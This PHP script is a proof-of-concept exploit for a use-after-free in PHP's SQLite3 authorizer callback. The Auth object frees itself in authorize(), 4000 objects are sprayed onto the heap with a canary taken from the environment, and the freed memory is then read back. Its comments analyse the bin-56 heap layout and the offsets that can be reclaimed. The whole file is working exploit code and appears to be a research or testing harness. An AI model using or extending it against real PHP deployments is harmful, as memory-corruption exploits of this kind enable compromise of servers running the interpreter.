<?php
// 22122 reclaim attempt — SQLite3 authorizer UAF
//
// UAF: Auth object (56 bytes, bin-56) freed inside its own authorize() callback
// when setAuthorizer(null) is called. $this->state then reads freed memory.
//
// access_offset=16 → zend_object.ce (class entry pointer).
// No bin-56 allocation type allows arbitrary data at offset 16:
//   zend_string (len 25-31): offset 16 = len field (uint64, always 25-31)
//   zend_object (1 prop):    offset 16 = ce pointer (class entry address)
//   zend_array:              offset 16 = arData pointer
// String val[] starts at offset 24, so canary cannot reach offset 16.

error_reporting(0);
gc_disable();
register_shutdown_function(function() { exit(0); });

$canary_hex = getenv('RECLAIM_CANARY');
if ($canary_hex === false) exit(1);

class Fake {
    public $pad;
}

class Auth {
    public string $state = "alive";

    public function authorize(int $action, ...$args): int {
        global $db;
        $db->setAuthorizer(null);

        $canary_bin = hex2bin(getenv('RECLAIM_CANARY'));
        $canary_bin = str_pad($canary_bin, 8, "\x00");
        $canary_int = unpack("q", substr($canary_bin, 0, 8))[1];

        for ($i = 0; $i < 4000; $i++) {
            $f = new Fake();
            $f->pad = $canary_int;
            $GLOBALS['_spray'][] = $f;
        }

        echo $this->state;
        return SQLite3::OK;
    }
}

$GLOBALS['_spray'] = [];

$db = new SQLite3(':memory:');
$auth = new Auth();
$db->setAuthorizer([$auth, 'authorize']);
unset($auth);

$db->exec('SELECT 1');
